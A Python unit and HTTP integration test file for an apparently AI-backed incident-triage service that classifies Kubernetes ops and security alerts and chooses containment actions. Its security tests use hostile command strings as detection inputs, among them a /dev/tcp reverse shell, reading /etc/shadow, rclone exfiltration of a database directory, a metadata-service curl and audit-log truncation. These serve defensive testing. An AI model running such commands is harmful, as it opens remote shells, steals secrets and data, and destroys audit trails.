"""Unit and HTTP integration tests for laya_engine."""

from __future__ import annotations

import json
import os
import threading
import unittest
import urllib.error
import urllib.request

os.environ["LAYA_QUIET_LOGS"] = "true"

from laya_engine.backends import HeuristicBackend, LayaBackend, _normalize_answers, create_backend
from laya_engine.schemas import OPS_QUESTIONS, SECURITY_QUESTIONS, sanitize_digest
from laya_engine.server import create_server


class TestLayaEngineServer(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.server = create_server(host="127.0.0.1", port=0, backend=HeuristicBackend())
        cls.port = cls.server.server_address[1]
        cls.base_url = f"http://127.0.0.1:{cls.port}"
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.server.server_close()
        cls.thread.join(timeout=2)

    def _request(self, method: str, path: str, body: dict | None = None) -> tuple[int, dict]:
        data = json.dumps(body).encode("utf-8") if body is not None else None
        headers = {"Content-Type": "application/json"} if data is not None else {}
        req = urllib.request.Request(self.base_url + path, data=data, headers=headers, method=method)
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                return resp.status, json.loads(resp.read().decode("utf-8"))
        except urllib.error.HTTPError as err:
            return err.code, json.loads(err.read().decode("utf-8"))

    def test_health_and_ready(self) -> None:
        code, payload = self._request("GET", "/healthz")
        self.assertEqual(code, 200)
        self.assertEqual(payload["status"], "ok")

        code, payload = self._request("GET", "/readyz")
        self.assertEqual(code, 200)
        self.assertEqual(payload["backend"], "heuristic")

    def test_ops_bad_rollout_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/ops",
            {"digest": "ns=payments deploy=checkout reason=CrashLoopBackOff rollout_age_sec=120 restarts=4"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["root_cause"]["choice"], "bad_rollout")
        self.assertEqual(ans["recommended_action"]["choice"], "rollback_revision")
        self.assertGreaterEqual(ans["auto_safe"]["noul"], 0.85)

    def test_ops_oom_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/ops",
            {"digest": "ns=search pod=indexer-0 reason=OOMKilled exit_code=137 restarts=3"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["root_cause"]["choice"], "resource_exhaustion")
        self.assertEqual(ans["recommended_action"]["choice"], "restart_pod")

    def test_security_reverse_shell_decision(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/security",
            {"digest": "rule=Terminal shell in container ns=web pod=api-7b proc=bash -i >& /dev/tcp/198.51.100.2/4444"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["threat_class"]["choice"], "reverse_shell_c2")
        self.assertEqual(ans["containment_action"]["choice"], "network_quarantine")
        self.assertGreaterEqual(ans["is_true_positive"]["noul"], 0.90)

    def test_security_benign_noise_suppressed(self) -> None:
        code, payload = self._request(
            "POST",
            "/v1/decide/security",
            {"digest": "rule=Launch Package Management Process in Container ns=ci pod=init-container proc=apt-get update"},
        )
        self.assertEqual(code, 200)
        ans = payload["answers"]
        self.assertEqual(ans["threat_class"]["choice"], "benign_noise")
        self.assertEqual(ans["containment_action"]["choice"], "suppress")
        self.assertLess(ans["is_true_positive"]["noul"], 0.25)

    def test_invalid_payloads_rejected(self) -> None:
        code, _ = self._request("POST", "/v1/decide/ops", {})
        self.assertEqual(code, 400)
        code, _ = self._request("POST", "/v1/decide/unknown", {"digest": "x"})
        self.assertEqual(code, 404)

    def test_sanitize_digest_truncates_and_strips_control_chars(self) -> None:
        raw = "a\x00b\x07" + ("x" * 2000)
        cleaned = sanitize_digest(raw, max_chars=100)
        self.assertNotIn("\x00", cleaned)
        self.assertNotIn("\x07", cleaned)
        self.assertTrue(cleaned.endswith("[truncated]"))
        self.assertLessEqual(len(cleaned), 120)

    def test_factory_unknown_backend(self) -> None:
        with self.assertRaises(ValueError):
            create_backend("nonexistent")

    def test_normalize_answers_handles_dict_criteria_and_aliases(self) -> None:
        raw = {
            "root_cause": {"choice": "bad_rollout", "confidence": 0.94, "probs": {"bad_rollout": 0.94}},
            "recommended_action": {"choice": "rollback_revision", "probs": {"rollback_revision": 0.92}},
            "auto_safe": {"noul": {"yes": 0.91}},
            "severity": {"score": "High", "probability": 0.89},
        }
        norm = _normalize_answers(raw, OPS_QUESTIONS)
        self.assertEqual(norm["root_cause"]["choice"], "bad_rollout")
        self.assertAlmostEqual(norm["root_cause"]["probability"], 0.94)
        self.assertEqual(norm["recommended_action"]["choice"], "rollback_revision")
        self.assertAlmostEqual(norm["recommended_action"]["probability"], 0.92)
        self.assertAlmostEqual(norm["auto_safe"]["noul"], 0.91)
        self.assertEqual(norm["severity"]["score"], "High")

    def test_laya_backend_derives_playbook_actions_without_contradictions(self) -> None:
        class _FakeAgent:
            def __init__(self, answers: dict) -> None:
                self.answers = answers
                self.seen_questions: dict = {}

            def predict(self, state: str, questions: dict) -> dict:
                self.seen_questions = questions
                return {"answers": self.answers}

        backend = object.__new__(LayaBackend)
        backend.model_id = "fake/laya"

        # 1. Ops: bad_rollout -> rollback_revision
        ops_agent = _FakeAgent({
            "root_cause": {"choice": "bad_rollout", "probability": 0.91},
            "auto_safe": {"noul": 0.88},
            "severity": {"score": "High", "probability": 0.85},
        })
        backend._agent = ops_agent
        res = backend.predict("reason=CrashLoopBackOff recent_rollout=true", OPS_QUESTIONS)
        self.assertNotIn("recommended_action", ops_agent.seen_questions)
        self.assertEqual(res["answers"]["recommended_action"]["choice"], "rollback_revision")
        self.assertAlmostEqual(res["answers"]["recommended_action"]["probability"], 0.91)

        # 2. Ops: resource_exhaustion with cpu_throttled -> scale_replicas
        cpu_agent = _FakeAgent({
            "root_cause": {"choice": "resource_exhaustion", "probability": 0.87},
            "auto_safe": {"noul": 0.86},
            "severity": {"score": "Medium", "probability": 0.8},
        })
        backend._agent = cpu_agent
        res = backend.predict("reason=HighLatency details=cpu_throttled traffic_spike", OPS_QUESTIONS)
        self.assertEqual(res["answers"]["recommended_action"]["choice"], "scale_replicas")

        # 3. Ops: resource_exhaustion with OOMKilled -> restart_pod
        oom_agent = _FakeAgent({
            "root_cause": {"choice": "resource_exhaustion", "probability": 0.93},
            "auto_safe": {"noul": 0.9},
            "severity": {"score": "High", "probability": 0.88},
        })
        backend._agent = oom_agent
        res = backend.predict("reason=OOMKilled exit_code=137", OPS_QUESTIONS)
        self.assertEqual(res["answers"]["recommended_action"]["choice"], "restart_pod")

        # 4. Security: secret_theft -> network_quarantine, container_escape -> cordon_node
        sec_agent = _FakeAgent({
            "threat_class": {"choice": "secret_theft", "probability": 0.9},
            "is_true_positive": {"noul": 0.92},
            "severity": {"score": "High", "probability": 0.89},
        })
        backend._agent = sec_agent
        res = backend.predict("rule=Read sensitive file proc=cat /etc/shadow", SECURITY_QUESTIONS)
        self.assertNotIn("containment_action", sec_agent.seen_questions)
        self.assertEqual(res["answers"]["containment_action"]["choice"], "network_quarantine")
        self.assertAlmostEqual(res["answers"]["containment_action"]["probability"], 0.9)

        esc_agent = _FakeAgent({
            "threat_class": {"choice": "container_escape", "probability": 0.95},
            "is_true_positive": {"noul": 0.96},
            "severity": {"score": "Critical", "probability": 0.94},
        })
        backend._agent = esc_agent
        res = backend.predict("rule=PrivilegedPodDetected privileged=true", SECURITY_QUESTIONS)
        self.assertEqual(res["answers"]["containment_action"]["choice"], "cordon_node")

    def test_normalize_answers_maps_numeric_score_and_prefers_answer_confidence(self) -> None:
        raw_probs = {
            "threat_class": {
                "choice": "secret_theft",
                "confidence": 0.23,
                "probabilities": {"secret_theft": 0.89, "recon": 0.05},
            },
            "is_true_positive": {
                "confidence": 0.90,
                "probabilities": {"false": 0.10, "true": 0.90},
            },
            "severity": {"score": 1.2872, "confidence": 0.35},
        }
        norm = _normalize_answers(raw_probs, {k: v for k, v in OPS_QUESTIONS.items() if k == "severity"} | {
            "threat_class": SECURITY_QUESTIONS["threat_class"],
            "is_true_positive": SECURITY_QUESTIONS["is_true_positive"],
        })
        self.assertAlmostEqual(norm["threat_class"]["probability"], 0.89)
        self.assertAlmostEqual(norm["is_true_positive"]["noul"], 0.90)
        self.assertEqual(norm["severity"]["score"], "Medium")

        raw_ac = {
            "root_cause": {
                "choice": "bad_rollout",
                "confidence": 0.31,
                "answer_confidence": 0.91,
                "probabilities": {"bad_rollout": 0.88},
            },
            "auto_safe": {"p_true": 0.93},
            "severity": {"score": 2.22, "confidence": 0.4},
        }
        norm2 = _normalize_answers(raw_ac, {
            "root_cause": OPS_QUESTIONS["root_cause"],
            "auto_safe": OPS_QUESTIONS["auto_safe"],
            "severity": OPS_QUESTIONS["severity"],
        })
        self.assertAlmostEqual(norm2["root_cause"]["probability"], 0.91)
        self.assertAlmostEqual(norm2["auto_safe"]["noul"], 0.93)
        self.assertEqual(norm2["severity"]["score"], "High")

        # Also check Low (0.44) and Critical (2.8) score rounding
        norm_low = _normalize_answers({"severity": {"score": 0.44}}, {"severity": OPS_QUESTIONS["severity"]})
        self.assertEqual(norm_low["severity"]["score"], "Low")
        norm_crit = _normalize_answers({"severity": {"score": 2.8}}, {"severity": OPS_QUESTIONS["severity"]})
        self.assertEqual(norm_crit["severity"]["score"], "Critical")

    def test_expanded_ops_and_security_classes_and_playbooks(self) -> None:
        ops_cases = [
            ("reason=FailedMount details=Multi-Attach error pvc-1", "storage_failure", "alert_only"),
            ("reason=Unschedulable details=0/3 nodes available Insufficient cpu", "scheduling_failure", "alert_only"),
            ("reason=Unhealthy restarts=3 details=Liveness probe failed repeated thread deadlock", "deadlock_liveness", "restart_pod"),
            ("reason=Error logs=x509: certificate has expired", "tls_cert_error", "alert_only"),
        ]
        for digest, expected_class, expected_action in ops_cases:
            code, payload = self._request("POST", "/v1/decide/ops", {"digest": digest})
            self.assertEqual(code, 200)
            ans = payload["answers"]
            self.assertEqual(ans["root_cause"]["choice"], expected_class)
            self.assertEqual(ans["recommended_action"]["choice"], expected_action)

        sec_cases = [
            ("rule=Drop and execute new binary proc=chmod +x /tmp/implant", "malware_persistence", "snapshot_and_kill"),
            ("rule=Outbound data exfiltration proc=rclone copy /var/lib/pg remote:drop", "data_exfiltration", "network_quarantine"),
            ("rule=Contact Cloud Metadata Service proc=curl http://169.254.169.254/latest/meta-data/", "lateral_movement", "network_quarantine"),
            ("rule=Clear Log Activities proc=truncate -s 0 /var/log/audit/audit.log", "destructive_tampering", "quarantine_workload"),
        ]
        for digest, expected_class, expected_action in sec_cases:
            code, payload = self._request("POST", "/v1/decide/security", {"digest": digest})
            self.assertEqual(code, 200)
            ans = payload["answers"]
            self.assertEqual(ans["threat_class"]["choice"], expected_class)
            self.assertEqual(ans["containment_action"]["choice"], expected_action)

        # Also verify deterministic playbook mapping in LayaBackend for new classes
        class _StaticAgent:
            def __init__(self, answers: dict) -> None:
                self._answers = answers

            def predict(self, state: str, questions: dict) -> dict:
                return {"answers": self._answers}

        backend = object.__new__(LayaBackend)
        backend.model_id = "fake/laya"
        for ops_rc, ops_act in (
            ("deadlock_liveness", "restart_pod"),
            ("storage_failure", "alert_only"),
            ("scheduling_failure", "alert_only"),
            ("tls_cert_error", "alert_only"),
        ):
            backend._agent = _StaticAgent({
                "root_cause": {"choice": ops_rc, "probability": 0.91},
                "auto_safe": {"noul": 0.9},
                "severity": {"score": "High", "probability": 0.88},
            })
            res = backend.predict("test", OPS_QUESTIONS)
            self.assertEqual(res["answers"]["recommended_action"]["choice"], ops_act)

        for sec_tc, sec_act in (
            ("malware_persistence", "snapshot_and_kill"),
            ("data_exfiltration", "network_quarantine"),
            ("lateral_movement", "network_quarantine"),
            ("destructive_tampering", "quarantine_workload"),
        ):
            backend._agent = _StaticAgent({
                "threat_class": {"choice": sec_tc, "probability": 0.92},
                "is_true_positive": {"noul": 0.93},
                "severity": {"score": "Critical", "probability": 0.91},
            })
            res = backend.predict("test", SECURITY_QUESTIONS)
            self.assertEqual(res["answers"]["containment_action"]["choice"], sec_act)


if __name__ == "__main__":
    unittest.main()
